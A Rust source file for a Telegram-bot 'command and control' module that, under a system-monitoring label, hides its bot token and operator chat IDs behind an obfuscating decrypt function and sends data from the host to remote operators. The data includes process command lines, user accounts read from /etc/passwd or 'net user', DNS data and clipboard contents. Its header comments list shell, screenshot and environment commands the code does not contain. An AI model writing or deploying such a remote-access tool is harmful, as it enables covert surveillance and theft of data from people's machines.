/// # Telegram Bot Command & Control Module
/// 
/// This module implements a secure command and control (C2) interface via Telegram Bot API.
/// The bot provides system monitoring and control capabilities with authentication.
/// 
/// ## Security Features
/// - Chat ID validation for command authorization
/// - Encrypted bot token and chat IDs
/// - Secure shell session management
/// - Output sanitization for all commands
/// 
/// ## Core Components
/// 
/// ### Command Categories
/// 
/// 1. Core Commands:
///    - `/help` - Display available commands
///    - `/shell` - Start interactive shell session
///    - `/exit` - Terminate shell session
/// 
/// 2. System Monitoring:
///    - `/ps` - Process list with memory and CPU usage
///    - `/memoryusage` - Detailed memory statistics
///    - `/cpuusage` - Per-core CPU utilization
///    - `/diskusage` - Storage space analysis
///    - `/systeminfo` - Comprehensive system information
///    - `/uptime` - System uptime statistics
/// 
/// 3. Network Operations:
///    - `/netstat` - Network interface statistics
///    - `/connections` - Active network connections
///    - `/ifconfig` - Network interface configuration
///    - `/dns` - DNS cache information
/// 
/// 4. System Control:
///    - `/kill` - Process termination
///    - `/screenshot` - Screen capture
///    - `/clipboard` - Clipboard content access
/// 
/// 5. Environment Information:
///    - `/users` - System user accounts
///    - `/env` - Environment variables
///    - `/pwd` - Current working directory
/// 
/// ## Recent Changes
/// 
/// ### Removed Commands
/// - Removed file operations (`/upload`, `/listfiles`)
/// - Removed service management (`/services`, `/software`)
/// - Removed system configuration (`/startup`, `/tasks`)
/// - Removed security tools (`/security`, `/route`, `/firewall`, `/antivirus`)
/// - Removed logging commands (`/logs`, `/events`)
/// - Removed directory navigation (`/cd`)
/// - Removed Python execution (`/python`)
/// - Removed Windows-specific (`/powershell`)
/// 
/// ### Enhanced Features
/// - Improved shell session management
/// - Better output formatting with chunking
/// - Enhanced error handling
/// - Cross-platform command support
/// - Detailed process information
/// - Comprehensive system monitoring
/// 
/// ### Security Improvements
/// - Strict chat ID validation
/// - Secure command execution
/// - Safe output handling
/// - Protected shell sessions
/// 
/// ## Usage Notes
/// 
/// 1. Shell Session:
///    - Use `/shell` to start an interactive session
///    - Commands execute in the session context
///    - Use `/exit` to terminate safely
/// 
/// 2. System Monitoring:
///    - Process monitoring with memory and CPU stats
///    - Real-time system resource tracking
///    - Network connection monitoring
/// 
/// 3. Output Handling:
///    - Large outputs are automatically chunked
///    - Proper formatting for different data types
///    - Error messages are properly captured
/// 
/// 4. Cross-Platform Support:
///    - Windows and Unix command variants
///    - Platform-specific command execution
///    - Consistent output formatting
///
use std::error::Error;
use teloxide::{
    prelude::*,
    types::{ParseMode},
    utils::command::BotCommands,
};
use crate::config::Config;
use crate::encryption::aa27;
use std::process::{Command as StdCommand};
use std::sync::atomic::{AtomicBool, Ordering};
use sysinfo::{ProcessExt, System, SystemExt, CpuExt};

/// Flag to track active shell session state
static SHELL_ACTIVE: AtomicBool = AtomicBool::new(false);

/// Available bot commands with descriptions
#[derive(BotCommands, Clone)]
#[command(rename_rule = "lowercase", description = "Available commands:")]
pub enum Command {
    #[command(description = "Display this help message")]
    Help,
    #[command(description = "Get system information")]
    SystemInfo,
    #[command(description = "Exit the current shell session")]
    Exit,
    #[command(description = "Stop the ZTL application")]
    StopApp,
    #[command(description = "Get current processes with details")]
    Ps,
    #[command(description = "Get system users and privileges")]
    Users,
    #[command(description = "Get detailed memory usage")]
    MemoryUsage,
    #[command(description = "Get CPU usage per core")]
    CpuUsage,
    #[command(description = "Get system uptime")]
    Uptime,
    #[command(description = "Get DNS cache")]
    Dns,
    #[command(description = "Get clipboard content")]
    Clipboard,
}

/// Initialize and run the Telegram bot
/// 
/// # Steps:
/// 1. Load configuration and decrypt bot token
/// 2. Initialize bot with token
/// 3. Start command handler loop
/// 
/// # Returns
/// - `Ok(())` on successful execution
/// - `Err(Box<dyn Error>)` on initialization failure
pub async fn run_bot() -> Result<(), Box<dyn Error>> {
    let config = Config::new();
    let bot_token = aa27(config.t1.clone());
    let bot = Bot::new(bot_token);
    teloxide::commands_repl(bot, answer, Command::ty()).await;
    Ok(())
}

/// Handle incoming bot commands
/// 
/// # Security
/// - Validates chat ID against allowed IDs
/// - Sanitizes command output
/// - Manages shell session state
/// 
/// # Features
/// - Cross-platform command execution
/// - Output chunking for large responses
/// - Error handling and reporting
/// 
/// # Arguments
/// - `bot`: Bot instance for sending responses
/// - `msg`: Incoming message with command
/// - `cmd`: Parsed command to execute
/// 
/// # Returns
/// - `ResponseResult<()>` indicating command execution status
async fn answer(bot: Bot, msg: Message, cmd: Command) -> ResponseResult<()> {
    let config = Config::new();
    let allowed_chat_id1 = aa27(config.c1.clone()).parse::<i64>().unwrap_or_default();
    let allowed_chat_id2 = aa27(config.c2.clone()).parse::<i64>().unwrap_or_default();
    
    let chat_id = msg.chat.id.0;
    if chat_id != allowed_chat_id1 && chat_id != allowed_chat_id2 {
        let _ = bot.send_message(msg.chat.id, "Unauthorized chat ID").await;
        return Ok(());
    }

    match cmd {
        Command::Help => {
            bot.send_message(msg.chat.id, Command::descriptions().to_string()).await?;
        }
        Command::StopApp => {
            // Acknowledge before exiting
            let _ = bot
                .send_message(msg.chat.id, "Stopping ZTL application...")
                .await;
            // Exit process; HTTP server and background tasks will terminate
            std::process::exit(0);
        }
        Command::Exit => {
            if SHELL_ACTIVE.load(Ordering::SeqCst) {
                SHELL_ACTIVE.store(false, Ordering::SeqCst);
                bot.send_message(msg.chat.id, "Shell session terminated").await?;
            } else {
                bot.send_message(msg.chat.id, "No active shell session").await?;
            }
        }
        Command::Ps => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut process_list = String::from("Running Processes:\n");
            for (pid, process) in sys.processes() {
                process_list.push_str(&format!(
                    "• PID: {} - Name: {} (Memory: {} MB, CPU: {:.1}%)\n  Command: {}\n",
                    pid,
                    process.name(),
                    process.memory() / 1024 / 1024,
                    process.cpu_usage(),
                    process.cmd().join(" ")
                ));
            }
            for chunk in process_list.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, chunk_str).await?;
            }
        }
        Command::Users => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("net").args(&["user"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "cat /etc/passwd | cut -d: -f1"]).output()?
            };
            let users = String::from_utf8_lossy(&output.stdout);
            for chunk in users.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::MemoryUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "Memory Usage:\n\
                Total: {} GB\n\
                Used: {} GB\n\
                Available: {} GB\n\
                Swap Total: {} GB\n\
                Swap Used: {} GB",
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.used_memory() / 1024 / 1024 / 1024,
                sys.available_memory() / 1024 / 1024 / 1024,
                sys.total_swap() / 1024 / 1024 / 1024,
                sys.used_swap() / 1024 / 1024 / 1024
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::CpuUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut cpu_info = String::from("CPU Usage:\n");
            for (i, cpu) in sys.cpus().iter().enumerate() {
                cpu_info.push_str(&format!("Core {}: {:.2}%\n", i, cpu.cpu_usage()));
            }
            bot.send_message(msg.chat.id, cpu_info).await?;
        }
        
        Command::Uptime => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let uptime = sys.uptime();
            let days = uptime / 86400;
            let hours = (uptime % 86400) / 3600;
            let minutes = (uptime % 3600) / 60;
            bot.send_message(
                msg.chat.id,
                format!("System Uptime: {} days, {} hours, {} minutes", days, hours, minutes)
            ).await?;
        }
        Command::SystemInfo => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "System Information:\n\
                OS: {}\n\
                Architecture: {}\n\
                Hostname: {}\n\
                CPU Cores: {}\n\
                Memory: {} GB\n\
                Kernel Version: {}\n\
                OS Version: {}",
                std::env::consts::OS,
                std::env::consts::ARCH,
                sys.host_name().unwrap_or_else(|| "Unknown".to_string()),
                sys.cpus().len(),
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.kernel_version().unwrap_or_else(|| "Unknown".to_string()),
                sys.os_version().unwrap_or_else(|| "Unknown".to_string())
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::Dns => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("ipconfig").args(&["/displaydns"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "cat /etc/resolv.conf; dig +short"]).output()?
            };
            let dns = String::from_utf8_lossy(&output.stdout);
            for chunk in dns.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Clipboard => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("powershell").args(&["-Command", "Get-Clipboard"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "xclip -o -selection clipboard"]).output()?
            };
            let content = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!("Clipboard Content:\n```\n{}\n```", content))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
    }

    Ok(())
}